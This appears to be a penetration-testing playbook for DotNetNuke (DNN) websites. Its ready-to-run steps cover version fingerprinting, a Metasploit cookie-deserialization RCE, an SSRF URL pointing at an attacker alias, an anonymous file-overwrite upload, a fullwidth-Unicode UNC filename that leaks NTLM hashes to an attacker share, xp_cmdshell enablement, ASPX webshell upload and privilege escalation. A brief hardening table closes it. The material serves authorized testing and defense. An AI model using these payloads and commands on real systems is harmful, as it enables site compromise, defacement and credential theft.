## Version & Environment Enumeration

**When to use:** First step on any DNN target — version decides every later technique.

Actions:
1. Read the `X-DNN` response header — discloses exact platform version.
2. Fetch `/Documentation/License.txt` for rough fingerprinting.
3. On very old installs, hit `/Install/Install.aspx?mode=install` — install wizard leaks version.
4. On 9.x, request `/API/PersonaBar/GetStatus` as a low-privilege user; JSON contains `dnnVersion`.
5. Probe `Providers/HtmlEditorProviders/DNNConnect.CKE/Browser/` — default CKEditor provider is the surface behind the 2025 upload/NTLM bugs.

```bash
curl -sk -D- -o/dev/null https://TARGET/
curl -sk https://TARGET/Documentation/License.txt | head -20
curl -sk https://TARGET/API/PersonaBar/GetStatus
```

Cookies seen on a live instance:

| Cookie | Meaning |
|---|---|
| `.DOTNETNUKE` | ASP.NET forms auth ticket |
| `DNNPersonalization` | XML/serialized user profile data (old versions) |

## Cookie Deserialization RCE (CVE-2017-9822 and follow-ups)

**When to use:** DNN ≤ 9.3.0-RC, unauthenticated, and the built-in 404 handler is enabled.

Preconditions: `DNNPersonalization` deserialized on every request; reachable 404 path.

Actions:
1. Confirm the cookie handling with a probe to a nonexistent path.
2. Launch the Metasploit module; it auto-selects the correct path for patched-but-vulnerable builds (CVE-2018-15811, CVE-2018-15812, CVE-2018-18325, CVE-2018-18326).

```
msf> use exploit/windows/http/dnn_cookie_deserialization_rce
msf> set RHOSTS
msf> set LHOST
msf> run
```

3. Trigger reliably through any path hitting the built-in DNN 404 page; module defaults to `/__`.

Version-specific requirements:

| Version | Extra requirement |
|---|---|
| 9.1.1 – 9.2.1 | Verified Registration leaks known plaintext (`{portalId}-{userId}`) → recover weak DES-protected cookie material |
| 9.2.0+ | Valid `.DOTNETNUKE` session cookie also required |
| 9.2.2 – 9.3.0-RC | `userId` is a GUID — collect several verification codes to make offline key search practical |

If self-registration is enabled, these "low-priv only" versions remain realistic Internet-facing targets.

## Server-Side Request Forgery (CVE-2025-32372)

**When to use:** DNN < 9.13.8 (patch released April 2025). Semi-blind SSRF — server issues arbitrary GETs on your behalf.

Root cause: prefix-based alias validation (`portal.example.com` matched `portal.example.com.attacker.tld`) instead of exact host/path matching.

Impacts: internal port scanning, cloud metadata service discovery, reaching hosts firewalled from the Internet.

Actions:
1. Stand up a callback listener (Burp Collaborator / Interactsh / plain HTTP listener).
2. Send the proxy request; the fetch happens in the background, so watch for callbacks rather than expecting a body.

```
https://TARGET/API/RemoteContentProxy?url=http://VALID-ALIAS.ATTACKER/poc
```

3. While testing, revisit the same image-fetch feature's earlier bug classes (CVE-2017-0929, CVE-2021-40186) during patch diffing — it has been fixed repeatedly.

## Anonymous CKE Upload / Content Overwrite (CVE-2025-64095)

**When to use:** DNN < 10.1.1, default HTML editor provider, unauthenticated.

Preconditions: `Providers/HtmlEditorProviders/DNNConnect.CKE/Browser/FileUploader.ashx` reachable anonymously; `overrideFiles=1` accepted.

1. POST the upload with an override flag to replace existing portal assets without logging in.

```
curl -sk -X POST \
'https://TARGET/Providers/HtmlEditorProviders/DNNConnect.CKE/Browser/FileUploader.ashx' \
-F 'file=@logo.svg;type=image/svg+xml' \
-F 'storageFolderID=1' \
-F 'portalID=0' \
-F 'overrideFiles=1' \
-F 'mode=Default'
```

2. Expect defacement / stored-XSS rather than instant ASPX RCE: uploads typically land in `Portals/_default/`, and the default editor path usually accepts images/SVGs, not server-executable extensions.

## NTLM Hash Exposure via Unicode-normalized UNC Filename (CVE-2025-52488)

**When to use:** DNN 6.0.0 – 9.x (< 10.0.1), same CKE upload surface; Windows host.

Preconditions: filename passes initial validation but normalizes into a UNC path later in the workflow. Fullwidth Unicode (U+FF3C, U+FF0E) becomes `\` and `.` late enough to reintroduce `\\attacker\share.jpg`.

1. Encode the filename with fullwidth characters:

```
filename="%EF%BC%BC%EF%BC%BCattacker%EF%BC%8Ecom%EF%BC%BCshare.jpg"
# => \\attacker.com\share.jpg after normalization
```

2. Submit it through the FileUploader.ashx endpoint (same fields as the CKE upload above).
3. Run Responder / `ntlmrelayx` and watch for **SMB** callbacks, not HTTP ones — the Windows host attempts outbound SMB auth and leaks NTLM material.

## IP Filter Bypass (CVE-2025-52487)

**When to use:** DNN < 10.0.1 where admins rely on Host/IP Filters for admin portal protection in a reverse-proxy setup.

1. Manipulate forwarding headers such as `X-Forwarded-For`.
2. Test the protected login flow through the **same proxy path normal users hit**, not by talking directly to the origin.

## SQL Console to RCE (Post-Auth)

**When to use:** Authenticated as administrator; DNN Settings → SQL query window executes against the site database; Microsoft SQL Server.

1. Enable `xp_cmdshell`.
2. Spawn a command.

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
GO
xp_cmdshell 'whoami';
```

## ASPX Webshell Upload (Post-Auth)

**When to use:** Authenticated as administrator; IIS-backed site.

1. Settings → Security → More → More Security Settings.
2. Append `aspx` (or `asp`) to Allowable File Extensions; Save.
3. Upload `shell.aspx` via `/admin/file-management`.
4. Trigger it at `/Portals/0/shell.aspx`.

Pre-9.13.2 note: DNN validated uploads by extension, not file content — renamed PE files (e.g. content starting with `MZ` named `payload.jpg`) could be staged in the portal file store. Not IIS RCE by itself, but a useful primitive for later overwrite/execution chains.

## Windows Privilege Escalation

**When to use:** Already executing code as `IIS AppPool\<Site>`.

Precondition: `SeImpersonatePrivilege` present.

- PrintSpoofer / RoguePotato / GodPotato for `SeImpersonatePrivilege`.
- SharpEfsPotato or other token/service-account escape primitives depending on OS build and patch level.

## Hardening / Blue Team

| Action | Detail |
|---|---|
| Upgrade | At least 10.1.1 — 9.13.8/9.13.9 only closes the older SSRF class |
| Stay on 9.x | Use latest 9.13.x and put CKE browser/upload endpoints behind upstream access control |
| Cleanup | Remove residual `InstallWizard.aspx*` after install |
| Egress | Block outbound SMB (445/139) |
| Proxy hygiene | Do not rely on DNN login IP filters unless the edge proxy overwrites forwarding headers |
| Block | Deny `/API/RemoteContentProxy` if unused |
| Block | Deny `/Providers/HtmlEditorProviders/DNNConnect.CKE/Browser/` if the editor isn't needed externally |
